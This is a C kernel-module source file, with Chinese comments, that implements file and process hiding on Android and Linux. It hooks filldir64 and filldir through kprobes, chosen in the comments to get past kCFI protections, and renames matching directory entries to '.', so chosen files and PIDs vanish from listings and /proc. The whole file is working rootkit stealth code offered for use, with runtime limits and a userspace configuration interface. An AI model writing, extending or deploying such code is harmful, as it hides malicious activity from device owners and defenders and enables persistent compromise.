/*
 * hide.c — 文件/进程隐藏 (kprobe, CFI 安全)
 *
 * 为什么不 inline hook:
 *   Android GKI 5.x+ 带 CFI (kCFI) + 只读 rodata。直接改函数头会触发
 *   CFI 校验崩溃或写保护页错误。kprobe 走内核断点机制注册回调, 不改
 *   代码段, 天然绕过 CFI。
 *
 * 原理: 钩 filldir64 (getdents64 的目录项回调), 在 pre_handler 里把
 *   目标目录项的名字替换为 "." 并置 namlen=1, 使该条目不再显示原名。
 *   文件隐藏按 basename 匹配, 进程隐藏按纯数字 PID 匹配。
 *
 * v3 改动 (DRIVER_PROMPT 6.5):
 *   1. 上限从写死改成可配 (insmod max_hidden_files= / max_hidden_pids=,
 *      运行期 OP_HIDE_CFG), 超限不再静默失败: 计数进 OP_DIAG 并返回
 *      -ENOSPC, 调用方能立刻知道「这次没藏住」。
 *   2. 同时挂 filldir64 和 filldir: 64 位进程走 filldir64, 32 位 compat
 *      进程走 filldir, 只挂一个的话另一条枚举路径会漏。
 *   3. 仍然是「过滤」而不是「删除」: 绕开 filldir 的枚举方式 (直接读
 *      /sys/module/...、自己的 getdents 实现) 依然可能穿帮, 这个前提
 *      写在文档里, 不要当成隐身。
 *
 * 未验证项 (依赖目标内核):
 *   1. filldir64 / filldir 符号可见性 (需 CONFIG_KALLSYMS_ALL)。
 *   2. filldir64 签名: (struct dir_context *ctx, const char *name,
 *      int namlen, loff_t offset, u64 ino, unsigned d_type)。
 *   3. arm64 参数寄存器: x0..x5 = ctx,name,namlen,offset,ino,d_type。
 *   4. 替换为 "." 的行为需在目标 libc (bionic) 上实测, 部分解析器
 *      可能仍显示空项, 但不显示原名。
 */

#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kprobes.h>
#include <generated/uapi/linux/version.h>
#include <linux/namei.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/limits.h>
#include <linux/uaccess.h>
#include <asm/ptrace.h>

#include "process.h"
#include "hide.h"
#include "comm.h"
#include "bnkrn_diag.h"

/* 编译期上限 (数组大小), 运行期上限只能 <= 这个值 */
#define HIDE_FILE_CAP BNKRN_HIDE_FILE_CAP   /* 64 */
#define HIDE_PID_CAP  BNKRN_HIDE_PID_CAP    /* 256 */
#define HIDE_HOOK_MAX 2

static char  hidden_files[HIDE_FILE_CAP][NAME_MAX];
static int   hidden_file_count;
static pid_t hidden_pids[HIDE_PID_CAP];
static int   hidden_pid_count;

/* 运行期上限: 默认与旧版一致 (16 文件 / 64 进程), 可以调大 */
static unsigned int max_hidden_files = 16;
static unsigned int max_hidden_pids = 64;
module_param(max_hidden_files, uint, 0644);
MODULE_PARM_DESC(max_hidden_files, "同时隐藏的文件名上限 (默认 16, 最大 64)");
module_param(max_hidden_pids, uint, 0644);
MODULE_PARM_DESC(max_hidden_pids, "同时隐藏的 pid 上限 (默认 64, 最大 256)");

static const char dot_name[] = ".";
static struct kprobe kp_filldir;        /* filldir64: 64 位枚举 */
static struct kprobe kp_filldir_compat; /* filldir:   32 位 compat 枚举 */
static int g_hook_cnt;

static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs);

/* 延迟注册: 首次 hide_* 时设置符号并注册, 避免符号不可见时模块加载失败 */
static int ensure_registered(void)
{
	static const char *const cands[HIDE_HOOK_MAX] = { "filldir64", "filldir" };
	struct kprobe *slots[HIDE_HOOK_MAX] = { &kp_filldir, &kp_filldir_compat };
	int ret = -ENOENT;
	int i;
	int ok = 0;

	if (g_hook_cnt)
		return 0;

	/* filldir64 在 GKI 里是 static 符号, 只有 kallsyms 才能查到;
	 * 不同内核版本可能只剩 filldir, 所以按候选表逐个试。
	 * 两个都挂是刻意的: 64 位进程走 filldir64, 32 位 compat 走 filldir。 */
	for (i = 0; i < HIDE_HOOK_MAX; i++)
	{
		memset(slots[i], 0, sizeof(*slots[i]));
		slots[i]->symbol_name = cands[i];
		slots[i]->pre_handler = filldir64_pre_handler;
		ret = register_kprobe(slots[i]);
		if (ret == 0)
		{
			ok++;
			pr_info("[bnkrn-hide] kprobe 挂在 %s addr=%px\n",
				cands[i], slots[i]->addr);
		}
		else
		{
			pr_info("[bnkrn-hide] kprobe 挂 %s 失败 ret=%d\n", cands[i], ret);
			memset(slots[i], 0, sizeof(*slots[i]));
		}
	}

	g_hook_cnt = ok;
	if (!ok)
	{
		/* 两个都挂不上: 用户态看到的"隐藏无效"就是这个原因, 保留错误码上报 */
		bnkrndiag_cnt(BNKRN_CNT_HIDE_FAIL, 1);
		bnkrndiag_warn("hidekprobe", (u32)(-ret), 0);
		return ret;
	}
	return 0;
}

static bool name_is_hidden(const char *name, int namlen)
{
	int i;

	/* 文件: basename 匹配 */
	for (i = 0; i < hidden_file_count; i++)
	{
		if (namlen == (int)strlen(hidden_files[i]) &&
		    strncmp(name, hidden_files[i], namlen) == 0)
			return true;
	}

	/* 进程: 纯数字 PID 匹配 */
	if (namlen > 0 && namlen <= 8)
	{
		char buf[16];
		long v;

		if (namlen >= (int)sizeof(buf))
			return false;
		memcpy(buf, name, namlen);
		buf[namlen] = '\0';
		if (kstrtol(buf, 10, &v) == 0)
		{
			for (i = 0; i < hidden_pid_count; i++)
				if (hidden_pids[i] == (pid_t)v)
					return true;
		}
	}
	return false;
}

static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *name;
	int namlen;

	(void)p;

#if defined(CONFIG_ARM64)
	name   = (const char *)regs->regs[1];
	namlen = (int)regs->regs[2];
#elif defined(CONFIG_X86_64)
	name   = (const char *)regs->rsi;
	namlen = (int)regs->rdx;
#else
	return 0;
#endif

	if (!name || namlen <= 0 || namlen >= NAME_MAX)
		return 0;

	if (name_is_hidden(name, namlen))
	{
		/* 替换为 "." 并置 namlen=1, 目录项不再显示原名 */
#if defined(CONFIG_ARM64)
		regs->regs[1] = (unsigned long)dot_name;
		regs->regs[2] = 1;
#elif defined(CONFIG_X86_64)
		regs->rsi = (unsigned long)dot_name;
		regs->rdx = 1;
#endif
	}
	return 0;
}

static void hide_clamp_limits(void)
{
	if (max_hidden_files < 1)
		max_hidden_files = 1;
	if (max_hidden_files > (unsigned int)HIDE_FILE_CAP)
		max_hidden_files = HIDE_FILE_CAP;
	if (max_hidden_pids < 1)
		max_hidden_pids = 1;
	if (max_hidden_pids > (unsigned int)HIDE_PID_CAP)
		max_hidden_pids = HIDE_PID_CAP;
}

static int hide_limit_drop(const char *tag, u64 v)
{
	/* 超限不再静默: 计数 + 告警环 + 明确错误码 */
	bnkrndiag_cnt(BNKRN_CNT_HIDE_DROP, 1);
	bnkrndiag_warn(tag, ENOSPC, v);
	return -ENOSPC;
}

int hide_file(const char *path)
{
	const char *base;
	int i;
	int ret;

	if (!path)
		return -EINVAL;

	hide_clamp_limits();

	base = strrchr(path, '/');
	base = base ? base + 1 : path;

	if (strlen(base) >= NAME_MAX)
		return -EINVAL;

	/* 已存在则只确保 kprobe 已注册 */
	for (i = 0; i < hidden_file_count; i++)
		if (!strcmp(hidden_files[i], base))
			return ensure_registered();

	if (hidden_file_count >= (int)max_hidden_files)
		return hide_limit_drop("hidefile", (u64)hidden_file_count);

	strncpy(hidden_files[hidden_file_count++], base, NAME_MAX - 1);
	ret = ensure_registered();
	if (ret)
		pr_info("[bnkrn-hide] hide_file(%s) 注册探针失败 ret=%d\n", base, ret);
	return ret;
}

int hide_process(pid_t pid)
{
	int i;
	int ret;

	hide_clamp_limits();

	for (i = 0; i < hidden_pid_count; i++)
		if (hidden_pids[i] == pid)
			return ensure_registered();

	if (hidden_pid_count >= (int)max_hidden_pids)
		return hide_limit_drop("hidepid", (u64)hidden_pid_count);

	hidden_pids[hidden_pid_count++] = pid;
	ret = ensure_registered();
	pr_info("[bnkrn-hide] hide_process(pid=%d) 探针 ret=%d 已登记=%d\n",
		pid, ret, hidden_pid_count);
	return ret;
}

int unhide_all(void)
{
	if (kp_filldir.addr)
		unregister_kprobe(&kp_filldir);
	if (kp_filldir_compat.addr)
		unregister_kprobe(&kp_filldir_compat);
	memset(&kp_filldir, 0, sizeof(kp_filldir));
	memset(&kp_filldir_compat, 0, sizeof(kp_filldir_compat));
	g_hook_cnt = 0;
	memset(hidden_files, 0, sizeof(hidden_files));
	memset(hidden_pids, 0, sizeof(hidden_pids));
	hidden_file_count = 0;
	hidden_pid_count = 0;
	return 0;
}

/* ---- OP_HIDE_CFG ---- */
long hide_cfg(unsigned long uarg)
{
	HIDE_CFG_REQUEST req;

	if (!uarg)
		return -EINVAL;
	if (copy_from_user(&req, (void __user *)uarg, sizeof(req)))
		return -EFAULT;

	if (req.max_files)
		max_hidden_files = req.max_files;
	if (req.max_pids)
		max_hidden_pids = req.max_pids;
	hide_clamp_limits();

	req.max_files = max_hidden_files;
	req.max_pids = max_hidden_pids;
	req.cur_files = (u32)hidden_file_count;
	req.cur_pids = (u32)hidden_pid_count;
	req.drops = (u32)bnkrndiag_cnt_get(BNKRN_CNT_HIDE_DROP);
	req.hooks = (u32)g_hook_cnt;

	if (copy_to_user((void __user *)uarg, &req, sizeof(req)))
		return -EFAULT;
	return 0;
}

MODULE_LICENSE("GPL");
